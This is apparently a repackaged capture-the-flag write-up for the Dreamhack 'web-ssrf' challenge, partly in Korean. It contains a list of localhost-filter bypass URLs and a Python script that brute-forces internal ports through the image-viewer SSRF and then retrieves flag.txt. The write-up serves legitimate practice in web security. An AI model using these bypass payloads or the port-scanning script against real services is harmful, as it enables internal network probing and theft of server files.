# web-ssrf

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-873FD3C69271FEAC`
> Repository: ymiwm/Dreamhack
> Original path: Wargame/web-ssrf/WriteUp.md
> Source: https://github.com/ymiwm/Dreamhack/blob/54e1b655cf143cc3ba5aeb5b8a1887b407ea5a09/Wargame/web-ssrf/WriteUp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Link (web-ssrf) Environment 1. Code Analysis[1] app.py Hint / /img_viewer local_server(local_host + local_port) run_local_server 2. Vulnerability[2] SSRF(Server Side Request Forgery) 3. Scenario[3] 4. Payload[4] 5. Exploit[5] 6. Conclusion[6]

## Concept

app.py Hint try: FLAG = open("./flag.txt", "r").read() # Flag is here!! except: FLAG = "[FLAG]" 이후 서버 생성 시 요청되는 위치에 사용된다. 현재 디렉토리의 flag.txt를 읽고 있으므로 app.py가 같은 디렉토리임을 기억하자. / app.route("/") def index(): return render_template("index.html") index.html을 표시해준다. /img_viewer @app.route("/img_viewer", methods=["GET", "POST"]) def img_viewer(): if request.method == "GET": return render_template("img_viewer.html") elif request.method == "POST": url = request.form.get("url", "") urlp = urlparse(url) if url[0] == "/": url = "http://localhost:8000" + url elif ("localhost" in urlp.netloc) or ("127.0.0.1" in urlp.netloc): data = open("error.png", "rb").read() img = base64.b64encode(data).decode("utf8") r

## Objective

Reproduce the documented solution for web-ssrf and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3. Scenario
- 5. Exploit

## Tools

python

## Phases

### analysis: 3. Scenario

1. 가용한 정보는 flag의 위치, 서버에 요청을 보낼 수 있는 페이지(/img_viewer), 서버의 리소스를 반환해주는 서버의 호스트 주소와 포트 번호 범위이다. 2. 확인된 취약점은 SSRF(Server Side Request Forgery)이다. 3. 스크립트를 통해 /img_viewer의 요청 부분에 Brute Force를 수행하여 서버 리소스에 접근 가능한 포트 번호를 찾는다.(필터링에 유의하자.) 4. /img_viewer에 찾아낸 주소의 flag.txt를 요청한다. 5. 반환된 값은 base64로 인코딩, utf8로 디코딩 된 값임을 유의하여 역순으로 flag.txt의 평문을 찾아낸다.

Documented artifact:
http://vcap.me:8000/
http://0x7f.0x00.0x00.0x01:8000/
http://0x7f000001:8000/
http://2130706433:8000/
http://Localhost:8000/
http://{target_ip}:8000/

### exploitation: 5. Exploit

1. exploit_adv.py 이후 열린 포트 번호를 찾기 위해 find_port()를 수행하여 Brute Force 공격을 수행한다. 찾은 포트로 flag.txt를 반환하는 요청을 수행한다. base64의 b64decode의 리턴값은 b'{value}'의 형식을 취한다는 점에 유의하자. (NOTFOUND_IMG = "iVBORw0KG"의 대입값은 base64로 인코딩 된 값으로 PNG를 나타낸다. 즉, 요청한 값은 flask 이외의 서비스 포트 서버임으로 PNG가 출력되면 안된다. PNG가 출력되었다는 것은 exceoption이 발생하여 웹 서비스의 error.png가 출력되었음을 의미한다.) 2. index 3. img_viewer 4. img_viewer - Normal 5. img_viewer - Not Found 6. Execute exploit.py

```python
#!/usr/bin/python3
import requests
from bs4 import BeautifulSoup
import base64
import sys
from tqdm import tqdm

# `src` value of "NOT FOUND X"
NOTFOUND_IMG = "iVBORw0KG"

def send_img(img_url):
    global chall_url
    data = {
        "url": img_url,
    }
    response = requests.post(chall_url, data=data)
    return response.text
    
    
def find_port():
    for port in tqdm(range(1500, 1801)):
        img_url = f"http://Localhost:{port}"
        if NOTFOUND_IMG not in send_img(img_url):
            print(f"Internal port number is: {port}")
            break
    return port
    
    
if __name__ == "__main__":
    chall_url = f"{sys.argv[1]}/img_viewer"
    internal_port = find_port()
    res = BeautifulSoup(send_img(f"http://Localhost:{internal_port}/flag.txt"), 'html.parser')
    print(base64.b64decode(res.find("img")["src"].split()[1]))
```

## Source

- Repository: `ymiwm/Dreamhack`
- Path: `Wargame/web-ssrf/WriteUp.md`
- Commit: `54e1b655cf143cc3ba5aeb5b8a1887b407ea5a09`
- URL: https://github.com/ymiwm/Dreamhack/blob/54e1b655cf143cc3ba5aeb5b8a1887b407ea5a09/Wargame/web-ssrf/WriteUp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
